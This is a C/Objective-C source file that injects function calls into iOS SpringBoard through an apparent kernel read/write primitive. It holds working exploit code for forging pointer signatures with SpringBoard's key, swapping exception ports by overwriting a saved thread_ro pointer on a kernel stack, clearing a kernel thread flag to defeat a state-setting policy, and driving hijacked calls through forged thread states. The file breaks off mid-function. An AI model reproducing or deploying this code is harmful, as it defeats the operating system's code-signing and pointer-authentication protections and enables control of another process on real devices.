// From jinsb and DuoLeft (GPL-3.0). Modified for CameraClick, 2026-12-31: only the main-queue pump is built, no hook
// port (step 6 below is gone), no target mode, a check for the right slice.
// Inject.m - gets function calls into SpringBoard (or an ordinary app) with a kernel read and a 64-bit kernel store
// (Kernel.h; iOS 27, SPTM/TXM).
//
// SpringBoard cannot map code of ours (TXM refuses a library whose trust level is below the main binary's), so
// everything is done with code SpringBoard already has. The kernel is needed only here, during the bootstrap:
//
//  1. A "signer" thread of this app gets SpringBoard's A-key selector (thread.jop_pid): it then produces the
//     pointer signatures SpringBoard accepts (pacia / pacda with any modifier).
//  2. Exception-port swap: thread_set_exception_ports(dummy thread of ours, ...) is validated against this app, then
//     blocks on the dummy's mutex (faked as held). While it sleeps, the saved thread_ro pointer on its kernel stack
//     is replaced with the one of a SpringBoard thread; released, the kernel installs our port on that thread.
//  3. A guard exception of type 7 (plain exception_triage(EXC_GUARD), no kill) is armed on that thread (AST).
//  4. Its exception arrives here with the thread state. iOS 27 refuses a new state from another process while the
//     thread is marked TH_IN_MACH_EXCEPTION (thread_set_state_internal, policy 15): the mark is cleared with one
//     kernel store before every reply. Each reply makes the thread call one function and fault on return.
//  5. ~40 such slow calls build the call pump (Pump.m) on SpringBoard's main queue, a second pump on a background
//     queue is built through the first one. The borrowed thread gets its original state back.
//  6. A second swap puts a port of this app on SpringBoard's MAIN thread for EXC_BAD_ACCESS with behavior
//     EXCEPTION_DEFAULT (no thread state in the reply, so policy 15 does not apply): the entry point of hooks (Hook.m).
// After that the kernel is not used again.
//
// Every store is one aligned qword (fc_kwrite64). A field of a thread that may run is only ever raised (one atomic
// store); fields that have to go down belong to threads that sleep meanwhile. All reads stay inside one zone element
// (kernel MTE: reading past an element panics).
#import <Foundation/Foundation.h>
#include <mach/mach.h>
#include <pthread.h>
#include <dlfcn.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <signal.h>
#include <objc/runtime.h>
#include "Kernel.h"
#import "krw_ext.h"
#include "Pump.h"
#include "Inject.h"

extern void app_log(const char *line);
extern kern_return_t bootstrap_look_up(mach_port_t bp, const char *name, mach_port_t *sp);
#include <mach-o/loader.h>
#include <sys/sysctl.h>
extern mach_port_t bootstrap_port;
static void L(NSString *f, ...) { va_list ap; va_start(ap, f); NSString *s = [[NSString alloc] initWithFormat:f arguments:ap]; va_end(ap); app_log(s.UTF8String); }

#define USTRIP 0x7fffffffffull
// Kernel structure offsets. All of them are set on the device (inj_discover) before the first store.
typedef struct {
    uint32_t o_task_proc;           // proc = task - o_task_proc
    uint32_t i_task_threads;        // task: queue head of its threads (pointers to thread bases, ends at the head address)
    uint32_t i_task_space;          // task: itk_space (signed)
    uint32_t i_space_table;         // ipc_space: is_table (signed, kalloc-array encoded); is_task follows 8 bytes later
    uint32_t i_port_receiver;       // ipc_port: receiver space
    uint32_t i_th_options;          // thread: options (TH_IN_MACH_EXCEPTION = 0x8000)
    uint32_t i_th_kstack;           // thread: kernel_stack
    uint32_t i_th_jop;              // thread: machine.jop_pid (rop_pid 8 bytes before)
    uint32_t i_th_excinfo;          // thread: mach_exc_info {os_reason, type, code, subcode}
    uint32_t i_th_tro;              // thread: t_tro (task_threads link 0x10 before)
    uint32_t i_th_mutex;            // thread: mutex (ast 4 bytes before, active bits 5 bytes before)
    uint32_t i_th_ctid;             // thread: ctid
    uint32_t i_tro_actions;         // thread_ro: exception actions (32 bytes each: port, flavor, behavior, ..)
    uint32_t i_proc_name;           // proc: p_name
} inj_offsets_t;
static inj_offsets_t g_off; static const inj_offsets_t *const O = &g_off; static int g_kerr, g_writes; static double g_t0;
#define STEP(fmt, ...) L(@"[INJ] %4.1f s, %2d writes: " fmt, CFAbsoluteTimeGetCurrent() - g_t0, g_writes, ##__VA_ARGS__)
#define CHECK(c, fmt, ...) do { if (!(c)) { L(@"[INJ] FAILED: " fmt, ##__VA_ARGS__); return -1; } } while (0)

// ---------------- kernel helpers ----------------
// Reads are copied out 16 bytes at a time (about 10 ms each); no read may cross the end of a zone element.
static int kr(uint64_t a, void *o, uint32_t n) { int e = fc_kread(a, o, n); if (e) g_kerr++; return e; }
static uint64_t k64(uint64_t a) { uint64_t v = 0; kr(a, &v, 8); return v; }
#define WIN 0x100
static int kw(const char *what, uint64_t a, uint64_t v) { g_writes++; int e = fc_kwrite64(what, a, v, 0); if (e) L(@"[INJ] store \"%s\" failed", what); return e; }
// A value read from the kernel is only followed when it looks like a pointer into this kernel's memory: non-null,
// 8-byte aligned, and in the same 1 TB region as this task (heap, read-only zone and kernel stacks all are, on
// kernels with 39-bit and with 47-bit pointers). A constant offset that is wrong for a kernel then ends a run with
// a message instead of a read of a wild address, which would panic.
static uint64_t g_task;
static int kp_ok(uint64_t p) { return p && !(p & 7) && ((p >> 40) & 0xffff) == ((g_task >> 40) & 0xffff); }
// A kalloc array pointer (is_table) keeps its size in its low bits and its kind in one address bit, the one below
// the sign bits: bit 46 on kernels with 47-bit addresses, bit 38 with 39-bit ones. Bit set: an element of a zone,
// size class in the low 5 bits. Bit clear: whole pages, page count in the low 14 bits, and the bit belongs back in.
static uint64_t tbl_decode(uint64_t v) {
    uint64_t kind = fc_kernel_39bit() ? 0x4000000000ull : 0x400000000000ull; v = fc_strip(v);
    return (v & kind) ? (v & ~0x1full) : ((v & ~(kind | 0x3fffull)) | kind);
}
// Kernel address of the port behind a name of this app. The entry table is reallocated whenever it grows, and reading
// freed memory panics (MTE): the table pointer is read again after the entry and must not have moved. Used once.
static uint64_t port_of(mach_port_name_t name) {
    uint64_t space = fc_strip(k64(g_task + O->i_task_space)), own[2] = {0};
    // the space must name this task as its owner (is_task follows is_table)
    if (!kp_ok(space) || kr(space + O->i_space_table, own, 16) || ((fc_strip(own[1]) ^ g_task) & 0x00ffffffffffffffull)) { L(@"[INJ] task+0x%x is not this task's port space (0x%llx, owner 0x%llx)", O->i_task_space, space, own[1]); return 0; }
    for (int i = 0; i < 4; i++) { uint64_t t0 = k64(space + O->i_space_table), tb = tbl_decode(t0); if (!kp_ok(tb)) { L(@"[INJ] port table pointer 0x%llx", t0); return 0; }
        uint64_t e = k64(tb + 24ull * (name >> 8)), t1 = k64(space + O->i_space_table); if (t0 == t1) return kp_ok(fc_strip(e)) ? fc_strip(e) : 0; }
    return 0;
}
// Kernel thread of one of our own, live pthreads: the object behind its thread port. This task's thread list is
// not walked: the kernel engine keeps worker threads coming and going, and reading a thread that was freed a moment
// ago is a tag check panic. The result is checked by the thread id stored in it.
static uint64_t g_first;        // this task's first (main) thread, from the task's queue: lives as long as the app
static uint64_t thread_of_port(mach_port_name_t name) {
    uint64_t kp = port_of(name), v[2] = {0}; if (!kp || kr(kp + O->i_port_receiver, v, 16)) return 0;
    return fc_strip(v[1]);
}
static uint64_t own_thread(pthread_t t, uint32_t *ctid) {
    uint64_t tid = 0, v[2] = {0}, th = thread_of_port(pthread_mach_thread_np(t)); pthread_threadid_np(t, &tid);
    // only an address in the neighbourhood of a known thread is read at all
    // (threads are 8-byte aligned: on the iPad Air 5 one sits at ...0b48)
    if (!th || (th & 0x7) || !g_first || ((th ^ g_first) & 0x00fffff000000000ull)) { L(@"[INJ] thread port 0x%x leads to 0x%llx - not a thread (this task's first thread is 0x%llx)", pthread_mach_thread_np(t), th, g_first); return 0; }
    if (kr(th + O->i_th_ctid - 8, v, 16)) return 0;
    if (v[0] != tid) { L(@"[INJ] thread 0x%llx has id 0x%llx, expected 0x%llx", th, v[0], tid); return 0; }
    if (ctid) *ctid = (uint32_t)v[1]; return th;
}

// ---------------- signer thread ----------------
// slot: +0 request (1 = pacia, 2 = pacib, 3 = pacda), +8 value, +16 modifier, +24 result, +32 heartbeat.
// Once its kernel thread carries SpringBoard's key selector it must not use any authenticated pointer: pure
// assembly, raw trap to yield.
// Requests come from another core: the request word is read with load-acquire and cleared with store-release, and
// the requester publishes it with a release store after value and modifier (ARM gives no ordering between plain
// stores to different addresses - with a spinning signer a request could be seen before its operands).
__attribute__((naked)) void rc_signer_entry(void *slot) {
    __asm__("mov x19, x0\n mov x20, #0\n"
            "1: ldr x8, [x19, #32]\n add x8, x8, #1\n str x8, [x19, #32]\n"
            "ldar x8, [x19]\n cbz x8, 5f\n mov x20, #0x80000\n"      // x20: spins left before sleeping again (requests come in bursts)
            "ldr x16, [x19, #8]\n ldr x17, [x19, #16]\n"
            "cmp x8, #1\n b.ne 2f\n .long 0xDAC10230\n b 6f\n"
            "2: cmp x8, #2\n b.ne 3f\n .long 0xDAC10630\n b 6f\n"
            "3: cmp x8, #3\n b.ne 4f\n .long 0xDAC10A30\n"
            "6: str x16, [x19, #24]\n stlr xzr, [x19]\n b 1b\n"
            "5: cbz x20, 4f\n sub x20, x20, #1\n b 1b\n"
            "4: mov x0, #0\n mov x1, #2\n mov x2, #1\n movn x16, #60\n svc #0x80\n b 1b\n");      // thread_switch(0, SWITCH_OPTION_WAIT, 1 ms)
}
static volatile uint64_t g_sg[8]; static pthread_mutex_t g_sglock = PTHREAD_MUTEX_INITIALIZER;
int g_inj_local;        // loopback mode: the "target" is this app itself (development / self test, no kernel)
static uint64_t sign_local(int op, uint64_t v, uint64_t m) {
    register uint64_t x16 __asm__("x16") = v; register uint64_t x17 __asm__("x17") = m;
    if (op == 1) __asm__ volatile(".long 0xDAC10230" : "+r"(x16) : "r"(x17)); else if (op == 2) __asm__ volatile(".long 0xDAC10630" : "+r"(x16) : "r"(x17)); else __asm__ volatile(".long 0xDAC10A30" : "+r"(x16) : "r"(x17));
    return x16;
}
static uint64_t sign_once(int op, uint64_t val, uint64_t mod) {
    __atomic_store_n(&g_sg[1], val, __ATOMIC_RELAXED); __atomic_store_n(&g_sg[2], mod, __ATOMIC_RELAXED); __atomic_store_n(&g_sg[0], (uint64_t)op, __ATOMIC_SEQ_CST);
    for (int i = 0; __atomic_load_n(&g_sg[0], __ATOMIC_SEQ_CST) && i < 2000000; i++) if (i > 2000) usleep(20);
    return __atomic_load_n(&g_sg[0], __ATOMIC_SEQ_CST) ? 0 : __atomic_load_n(&g_sg[3], __ATOMIC_SEQ_CST);
}
// Every signature is made twice and must come out the same (a wrong one would crash SpringBoard).
// Target mode (launch argument target=<process name>): the target is an ordinary app instead of SpringBoard.
// g_nopac (argument nopac): the target is an arm64 (not arm64e) process - its pointers carry no signatures, thread
// states go in and out with the NO_PTRAUTH flag, nothing is signed and the signer thread is not needed.
static NSString *const g_target = nil, *const g_tdir = nil; static const int g_nopac = 0, g_live = 0; static int g_inj_armed;  // CameraClick: always SpringBoard      /* live: target and this app are both on screen (side by side) - kernel access stays, the plain one-part flow is used */
static uint64_t g_candX[8], g_candT[8]; static int g_ncand;
uint64_t inj_sign(int op, uint64_t val, uint64_t mod) {
    if (g_nopac) return val;
    if (g_inj_local) return sign_local(op, val, mod);
    pthread_mutex_lock(&g_sglock); uint64_t a = sign_once(op, val, mod), b = sign_once(op, val, mod);
    if (a != b) { uint64_t c = sign_once(op, val, mod), d = sign_once(op, val, mod); L(@"[INJ] signer gave two answers (%llx %llx %llx %llx)", a, b, c, d); a = c == d ? c : 0; }
    pthread_mutex_unlock(&g_sglock); return a;
}
// Loopback check of the signer protocol: the signer thread (own keys here) against direct signing, under load.
int inj_signer_selftest(void) {
    pthread_t t; if (pthread_create(&t, NULL, (void *(*)(void *))rc_signer_entry, (void *)g_sg)) return -1; int bad = 0, n = 300000; double t0 = CFAbsoluteTimeGetCurrent();
    for (int i = 0; i < n; i++) { uint64_t v = (((uint64_t)arc4random() << 32) | arc4random()) & USTRIP, m = ((uint64_t)arc4random() << 32) | arc4random(); int op = 1 + i % 3;
        if (sign_once(op, v, m) != sign_local(op, v, m)) bad++; if (i % 50000 == 49999) usleep(3000); }       // pauses let the signer fall asleep and wake again
    L(@"[INJ] signer self test: %d requests, %d wrong, %.1f us each", n, bad, (CFAbsoluteTimeGetCurrent() - t0) * 1e6 / n); return bad;
}
static uint64_t sign_fn(uint64_t addr) { return inj_sign(1, addr & USTRIP, 0); }

// ---------------- exception messages ----------------
#pragma pack(push, 4)
typedef struct { uint64_t x[29], fp, lr, sp, pc; uint32_t cpsr, flags; } rstate;
typedef struct { mach_msg_header_t h; NDR_record_t ndr; int32_t exc; uint32_t ncode; int64_t code[2]; int32_t flavor; uint32_t cnt; rstate st; uint8_t pad[64]; } exc_state_msg;
typedef struct { mach_msg_header_t h; NDR_record_t ndr; kern_return_t ret; int32_t flavor; uint32_t cnt; rstate st; } exc_state_reply;
#pragma pack(pop)
static int exc_recv(mach_port_t port, void *buf, uint32_t size, int timeout_ms) {
    return mach_msg(buf, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, size, port, (mach_msg_timeout_t)timeout_ms, MACH_PORT_NULL) == KERN_SUCCESS ? 0 : -1;
}

// ---------------- slow calls on the borrowed SpringBoard thread ----------------
static mach_port_t g_E1; static uint64_t g_X; static exc_state_msg g_cur; static rstate g_orig; static uint64_t g_csp; static int g_slow;
static uint64_t pcmod(uint32_t flags, uint64_t disc) { uint64_t div = flags & 0xff000000u; return div ? (disc << 48) | div : disc; }
// policy 15: clear TH_IN_MACH_EXCEPTION (options bit 15). The thread sleeps in the exception at that time.
static int unflag(void) {
    uint64_t a = g_X + O->i_th_options, q = 0;
    if (kr(a, &q, 8)) return -1;
    if (!(q & 0x8000)) { if (g_target) return 0;       // an ordinary app: the mark may not be there at all
        L(@"[INJ] thread is not inside an exception (options 0x%llx)", q); return -1; }
    return kw("exception mark", a, q & ~0x8000ull);
}
static int slow_reply(const rstate *st) {
    if (!g_inj_armed && unflag()) return -1;       // target mode: an ordinary app's thread state may be set from a reply as it is
    exc_state_reply r; memset(&r, 0, sizeof r); r.h.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0); r.h.msgh_size = sizeof r;
    r.h.msgh_remote_port = g_cur.h.msgh_remote_port; r.h.msgh_id = g_cur.h.msgh_id + 100; r.ndr = g_cur.ndr; r.flavor = 6; r.cnt = 68; r.st = *st;
    return mach_msg(&r.h, MACH_SEND_MSG, sizeof r, 0, MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL) == KERN_SUCCESS ? 0 : -1;
}
// Return address of slow calls. It must be a MISALIGNED pc: that raises a pc-alignment exception (EXC_BAD_ACCESS,
// code EXC_ARM_DA_ALIGN) which goes to the exception port. An aligned unmapped address is an execute fault on an
// unsigned page instead: code signing kills the process (this killed SpringBoard twice).
#define FA_SLOW 0x401ull
// target mode: another armed thread raised its exception meanwhile - it continues with the state it has
static int g_others;
static void reply_unchanged(const exc_state_msg *m) {
    exc_state_reply r; memset(&r, 0, sizeof r); r.h.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0); r.h.msgh_size = sizeof r;
    r.h.msgh_remote_port = m->h.msgh_remote_port; r.h.msgh_id = m->h.msgh_id + 100; r.ndr = m->ndr; r.flavor = 6; r.cnt = 68; r.st = m->st;
    mach_msg(&r.h, MACH_SEND_MSG, sizeof r, 0, MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL); g_others++;
}
static int exc_recv_mine(int timeout_ms) {
    for (;;) { static exc_state_msg t; if (exc_recv(g_E1, &t, sizeof t, timeout_ms)) return -1;
        if (g_inj_armed && t.exc == EXC_GUARD) { reply_unchanged(&t); continue; }
        g_cur = t; return 0; }
}
int g_slow_to_ = 15000;
static int slow_call(uint64_t fn, const uint64_t a[8], uint64_t *ret) {
    rstate st = g_cur.st; uint32_t fl = st.flags; memcpy(st.x, a, 64);
    st.pc = inj_sign(1, fn & USTRIP, pcmod(fl, 0x7481)); st.lr = inj_sign(1, FA_SLOW, pcmod(fl, 0x77D3)); st.sp = inj_sign(3, g_csp, 0xCBED); st.flags = g_nopac ? fl : fl & 0xff000000u;
    if (!st.pc || !st.lr || !st.sp || slow_reply(&st)) return -1;
    extern int g_slow_to_; if (exc_recv_mine(g_slow_to_)) { L(@"[INJ] no exception after a call"); return -1; }
    if (g_cur.exc != EXC_BAD_ACCESS || (g_cur.st.pc & USTRIP) != FA_SLOW) { L(@"[INJ] unexpected exception %d code %llx %llx pc %llx", g_cur.exc, g_cur.code[0], g_cur.code[1], g_cur.st.pc & USTRIP); return -1; }
    g_slow++; if (ret) *ret = g_cur.st.x[0]; return 0;
}
static int slow_restore(void) {
    if (g_nopac) return slow_reply(&g_orig);
    rstate st = g_orig; uint32_t fl = g_cur.st.flags, nfl = fl & 0xff000000u;
    st.pc = inj_sign(1, g_orig.pc & USTRIP, pcmod(fl, 0x7481));
    if (g_orig.flags & 2) nfl |= 2; else st.lr = inj_sign(1, g_orig.lr & USTRIP, pcmod(fl, 0x77D3));
    st.flags = nfl; return slow_reply(&st);
}
static int g_slowerr;
static uint64_t slow_caller(void *ctx, uint64_t fn, const uint64_t a[8], int retain) {
    uint64_t r = 0; if (slow_call(fn, a, &r)) { g_slowerr++; return 0; }
    if (retain && r) { uint64_t b[8] = { r }; if (slow_call(pump_sym("objc_retain"), b, NULL)) g_slowerr++; }
    return r;
}

// ---------------- exception-port swap ----------------
static uint64_t g_O, g_D; static uint32_t g_Octid; static mach_port_t g_dport;
typedef struct { uint32_t flags, ast, L0, tsid, lo, hi; } dmutex;
static int dm_read(dmutex *m) { uint8_t b[0x18]; if (kr(g_D + O->i_th_mutex - 8, b, 0x18)) return -1; memcpy(m, b, 0x18); return 0; }
// dummy mutex state.lo := v (owner ctid | flags), turnstile id := tsid. The mutex is two qwords: {group, tsid} and {state, 0}.
static int dm_set(uint32_t v, uint32_t tsid) {
    dmutex m; uint64_t M = g_D + O->i_th_mutex; if (dm_read(&m)) return -1;
    if (m.ast || m.hi || (m.L0 >> 24) != 0x22) { L(@"[INJ] dummy mutex not as expected (ast %x L0 %x hi %x)", m.ast, m.L0, m.hi); return -1; }
    if (kw("mutex state", M + 8, v)) return -1;
    if (m.tsid != tsid && kw("mutex tsid", M, ((uint64_t)tsid << 32) | m.L0)) return -1;
    if (dm_read(&m) || m.lo != v || m.tsid != tsid || (m.L0 >> 24) != 0x22 || m.ast || m.hi) { L(@"[INJ] dummy mutex readback wrong"); return -1; }
    return 0;
}
typedef struct { mach_port_t port; uint32_t mask, behavior; kern_return_t kr; volatile int done, go; } swap_arg;
// parked until go != 0 (1: make the call, -1: give up), so that it exists and is located before the dummy's mutex is touched
static void *swap_helper(void *p) { swap_arg *a = p; while (!a->go) usleep(1000);
    if (a->go > 0) a->kr = thread_set_exception_ports(g_dport, a->mask, a->port, a->behavior, ARM_THREAD_STATE64); a->done = 1; return NULL; }
// installs (port, behavior) for the exceptions in `mask` on the kernel thread whose thread_ro is tro
//
// While the dummy's mutex is held by the fake owner, anything that takes this task's lock and then a thread's mutex
// (a system daemon that looks at this app: task_update_cpu_time_qos_stats) sleeps on it with the task lock held.
// Nothing in here may need the task lock during that time, or nobody ever releases the mutex and the whole device
// stands still until the watchdog restarts it. That happened on 2026-12-31 00:31:28: powerexceptionsd came 0.1 ms
// before a kernel read of this thread, and that read had to create a model file (the create needs the task's map,
// so its lock). Therefore:
//   * the helper thread is created and looked up first (thread creation takes the task lock);
//   * the ANE carrier runs in quiet mode (krw_quiet_begin): its files are there already, and Q_RESERVE of them are
//     only for the release;
//   * the mutex is held for one short stretch of the helper's stack at a time; where the slot was is remembered.
// How many files: a read whose address lies below the one before it, and an exact store, take about 15 loads on the
// ANE of the A20 (seven control words, zero + max each, and the store); a read further up takes one per 16 bytes.
#define Q_FILES   384
#define Q_RESERVE 176           // for the store into the stack and the release
#define Q_STRETCH 84            // the stack's address and one stretch of it
static int g_slot = -1;         // offset of the saved thread_ro in the helper's kernel stack (the same for every call on a kernel)
static NSString *slot_key(void) { char b[32] = {0}, h[32] = {0}; size_t n = sizeof b - 1, m = sizeof h - 1; sysctlbyname("kern.osversion", b, &n, NULL, 0); sysctlbyname("hw.machine", h, &m, NULL, 0); return [NSString stringWithFormat:@"inj.slot.%s.%s", h, b]; }
static int dm_free(const dmutex *m) { return (m->lo & 0x3fffffffu) != (g_Octid & 0x3fffffffu); }
// owner 0 + NEEDS_WAKEUP. Done as soon as the fake owner is gone - after that the mutex belongs to whoever took it.
static int dm_release(void) {
    for (int i = 0; i < 6; i++) { dmutex m; if (dm_read(&m)) { usleep(2000); continue; } if (dm_free(&m)) return 0;
        g_writes++; fc_kwrite64("mutex release", g_D + O->i_th_mutex + 8, 0x40000000u, 1);
        for (int k = 0; k < 10; k++) { if (!dm_read(&m) && dm_free(&m)) return 0; usleep(1000); } }
    return -1;
}
// One round. Reads the helper's stack from `at` on, `len` bytes. 0 = installed, 1 = the slot is not there, -1 = failed.
static int swap_round(uint64_t tro, uint32_t mask, mach_port_t port, uint32_t behavior, int at, int len, double *held) {
    static uint8_t pg[0x4000]; dmutex m; uint64_t D_tro = k64(g_D + O->i_th_tro); if (dm_read(&m)) return -1;
    CHECK(m.lo == 0 && m.tsid == 0, "dummy mutex busy (%x %x)", m.lo, m.tsid);
    static swap_arg args[40]; static int nargs; CHECK(nargs < 40, "too many rounds");
    swap_arg *a = &args[nargs++]; *a = (swap_arg){ port, mask, behavior, -1, 0 }; pthread_t t; if (pthread_create(&t, NULL, swap_helper, a)) return -1;
    uint64_t H = own_thread(t, NULL);        // (its kernel stack exists only while it sits in the call: read later)
    if (!H) { a->go = -1; L(@"[INJ] helper kernel thread not found"); return -1; }
    unsigned files = krw_quiet_begin(Q_FILES);
    if (files < Q_FILES) { a->go = -1; krw_quiet_end(); L(@"[INJ] FAILED: only %u of %d model files prepared (%@)", files, Q_FILES, krw_last_error()); return -1; }
    // ---- from here to the release: no file, no thread, no log line ----
    double t0 = CFAbsoluteTimeGetCurrent();
    if (dm_set(g_Octid, 0)) { a->go = -1; if (!dm_read(&m) && !dm_free(&m)) dm_set(0, 0); krw_quiet_end(); return -1; }
    a->go = 1; int blocked = 0; useconds_t nap = 2000;
    while (CFAbsoluteTimeGetCurrent() - t0 < 3 && !a->done && krw_quiet_left() > Q_RESERVE + Q_STRETCH) { usleep(nap); if (nap < 100000) nap *= 2; if (dm_read(&m)) break; if (m.lo == (g_Octid | 0x40000000u) && m.tsid) { blocked = 1; break; } }
    if (!blocked) {     // undo the fake lock if nobody waits on it
        int e = m.tsid ? dm_release() : dm_set(0, 0); double h = CFAbsoluteTimeGetCurrent() - t0; if (m.tsid) thread_set_exception_ports(g_dport, 0, port, behavior, ARM_THREAD_STATE64); krw_quiet_end();
        L(@"[INJ] helper did not block (done %d kr 0x%x state %x, released %d after %.2f s)", a->done, a->kr, m.lo, !e, h); return -1; }
    // from here on the helper sleeps on the fake lock: whatever happens, the release below must run
    uint64_t ks = k64(H + O->i_th_kstack), slot = 0; int e = kp_ok(ks) ? 0 : -1, end = MIN(at + len, 0x4000);
    // The frame of the sleeping call: the dummy's thread_ro, the mask two words on, the dummy thread and the helper
    // thread at +7 and +8, the helper thread also three words before it.
    if (!e && !kr(ks + at, pg + at, end - at)) for (int o = (at + 0x18 + 7) & ~7; o + 0x48 <= end; o += 8) { uint64_t *q = (uint64_t *)(pg + o);
        if (q[0] == D_tro && q[2] == mask && q[7] == g_D && q[8] == H && q[-3] == H) { slot = ks + o; break; } }
    int w = !slot ? 0 : fc_kwrite64("stack thread_ro", slot, tro, 0); if (slot) g_writes++;
    // release, then a real lock/unlock by this thread (the registered inheritor) wakes the helper
    int rel = dm_release(); *held = CFAbsoluteTimeGetCurrent() - t0; unsigned left = krw_quiet_left(), misses = krw_quiet_misses();
    kern_return_t k = rel ? KERN_FAILURE : thread_set_exception_ports(g_dport, 0, port, behavior, ARM_THREAD_STATE64);
    // ---- the mutex is free again ----
    for (int i = 0; i < 100 && !a->done && !rel; i++) usleep(50000);
    krw_quiet_end();
    CHECK(!rel, "could not release the dummy mutex - helper stays blocked");
    CHECK(k == KERN_SUCCESS && a->done && a->kr == KERN_SUCCESS, "swap call results %d / done %d kr 0x%x", k, a->done, a->kr);
    if (dm_read(&m) || m.lo || m.tsid) L(@"[INJ] warning: dummy mutex left as %x / %x", m.lo, m.tsid);
    L(@"[INJ] helper stack +0x%x..0x%x: %@; mutex held %.2f s, %u files left, %u created", at, end, slot ? [NSString stringWithFormat:@"slot at +0x%llx", slot - ks] : @"no slot", *held, left, misses);
    if (e || w) return -1;
    if (!slot) return 1;
    if (g_slot != (int)(slot - ks)) { g_slot = (int)(slot - ks); [NSUserDefaults.standardUserDefaults setInteger:g_slot forKey:slot_key()]; }
    return 0;
}
static int swap_ports(uint64_t tro, uint32_t mask, mach_port_t port, uint32_t behavior) {
    double held = 0; int r = 1;
    if (g_slot < 0) { NSInteger v = [NSUserDefaults.standardUserDefaults integerForKey:slot_key()]; if (v >= 0x18 && v < 0x4000 - 0x48 && !(v & 7)) g_slot = (int)v; }
    if (g_slot >= 0) r = swap_round(tro, mask, port, behavior, (g_slot - 0x18) & ~0xf, 0x70, &held);
    // not known yet: from the top of the 16 KB stack downwards, one stretch per round, each overlapping the one above it
    for (int top = 0x4000; r == 1 && top >= 0x4000 - 14 * 0x1a0; top -= 0x1a0) r = swap_round(tro, mask, port, behavior, top - 0x200, 0x200, &held);
    CHECK(r != 1, "saved thread_ro not found on the helper's kernel stack");
    if (r) return -1;
    uint64_t act = k64(tro + O->i_tro_actions); CHECK(kp_ok(act), "no exception actions on the target (0x%llx)", act);
    for (int i = 1; i < 14; i++) if (mask & (1u << i)) { uint8_t ent[0x18]; if (kr(act + 32ull * i, ent, 0x18)) return -1;
        CHECK(*(uint64_t *)ent && *(uint32_t *)(ent + 12) == behavior, "action %d not installed", i); }
    return 0;
}

// ---------------- the bootstrap ----------------
Pump g_pumpA; int g_inj_ready; uint64_t g_inj_sbpid;
static int swap_ports(uint64_t tro, uint32_t mask, mach_port_t port, uint32_t behavior);
static void *pause_main(void *p) { for (;;) pause(); return NULL; }

static int bootstrap_main(void);
static void *bootstrap_thread(void *p) { *(int *)p = bootstrap_main(); return NULL; }
// The work runs on a fresh thread: it is the fake owner of the dummy's mutex, and as the newest thread of the task
// its kernel thread is found without walking past other threads.
int inject_bootstrap(void) { int r = -1; pthread_t t; if (pthread_create(&t, NULL, bootstrap_thread, &r)) return -1; pthread_join(t, NULL); return r; }

// ---------------- injection offsets, found on the device ----------------
// Nine fields have had the same value on every 27.0 kernel looked at (7 kernels, A13 ... M5) and are checked by the
// reads of the bootstrap before anything is written (see INJECT_OFFSETS.md): they are defaults here. The fields of
// struct thread behind machine.jop_pid move from chip to chip (0x408 ... 0x428 for t_tro), together:
//     mutex = t_tro + 0x20, mach_exc_info = t_tro - 0x60, ctid = t_tro + 0xd8 (0xd0 on A13; thread_id is the word before it).
// So: read this app's newest kernel thread (0x600 bytes; the thread zone element is >= 0x780 everywhere), find one of
// this app's own thread ids in it, and check the four neighbours that can be checked:
//     list link before t_tro ends at the task's queue head, *t_tro points back to the thread, the state byte before
//     the mutex is 0x07, mach_exc_info is zero, {0, rop_pid, jop_pid} at jop_pid equals the task's pair.
static int inj_discover(void) {
    inj_offsets_t d = g_off;
    d.i_task_threads = 0x50; d.i_task_space = 0x310; d.i_space_table = 0x48; d.i_port_receiver = 0x48; d.i_th_options = 0xC8; d.i_th_kstack = 0xF0; d.i_th_jop = 0x1D8; d.i_tro_actions = 0x30; d.i_proc_name = 0x56D;
    enum { TW = 0x600, KW = 0x680 }; static uint8_t tb[TW], kb[KW]; uint64_t q[3], tids[64]; int ntid = 0;
    uint64_t head = g_task + d.i_task_threads, th = 0; int X = -1, nx = 0;
    // The thread read is the FIRST of the task's queue: the main thread, which is never freed.
    for (int attempt = 0; attempt < 6 && nx != 1; attempt++) {
        if (attempt) usleep(150000);
        if (kr(head, q, 0x18)) return -1; th = q[0];
        CHECK(th && th != head && ((th >> 40) & 0xffff) == ((g_task >> 40) & 0xffff) && !(th & 7), "offsets: task thread queue looks wrong (0x%llx 0x%llx)", q[0], q[1]);
        if (kr(th, tb, TW)) return -1;
        thread_act_array_t acts; mach_msg_type_number_t na = 0; ntid = 0;
        if (task_threads(mach_task_self(), &acts, &na) == KERN_SUCCESS) { for (unsigned i = 0; i < na; i++) { thread_identifier_info_data_t ii; mach_msg_type_number_t c = THREAD_IDENTIFIER_INFO_COUNT;
                if (ntid < 64 && thread_info(acts[i], THREAD_IDENTIFIER_INFO, (thread_info_t)&ii, &c) == KERN_SUCCESS) tids[ntid++] = ii.thread_id; mach_port_deallocate(mach_task_self(), acts[i]); }
            vm_deallocate(mach_task_self(), (vm_address_t)acts, na * sizeof(thread_act_t)); }
        X = -1; nx = 0; for (int o = 0x300; o + 16 <= TW; o += 8) { uint64_t v; memcpy(&v, tb + o, 8); for (int i = 0; i < ntid; i++) if (v == tids[i] && v > 0x100) { if (X < 0) X = o; nx++; } }
    }
    if (nx != 1) { NSMutableString *m = [NSMutableString string]; for (int o = 0x300; o + 8 <= TW; o += 8) { uint64_t v; memcpy(&v, tb + o, 8); if (v > 0x100 && v < 0x4000000) [m appendFormat:@" %x:%llx", o, v]; }
        L(@"[INJ] offsets: %d own thread ids (first 0x%llx); small words in the thread:%@", ntid, ntid ? tids[0] : 0, m); }
    CHECK(nx == 1, "offsets: thread id found %d times in the first thread", nx);
    if (kr(g_task, kb, KW)) return -1;
    // t_tro is looked for, not computed from ctid: the distance between the two is 0xd8 on most kernels and 0xd0 on
    // A13 (t_tro 0x408 there). It is the one word that follows a list link ending at the task's queue head and
    // points to a thread_ro whose first word points back to this thread.
    uint32_t ctid = X + 8, tro = 0; int ntro = 0;
    for (uint32_t o = 0x380; o + 8 <= ctid && o + 8 <= TW; o += 8) {
        uint64_t prev, cand; memcpy(&prev, tb + o - 8, 8); memcpy(&cand, tb + o, 8);
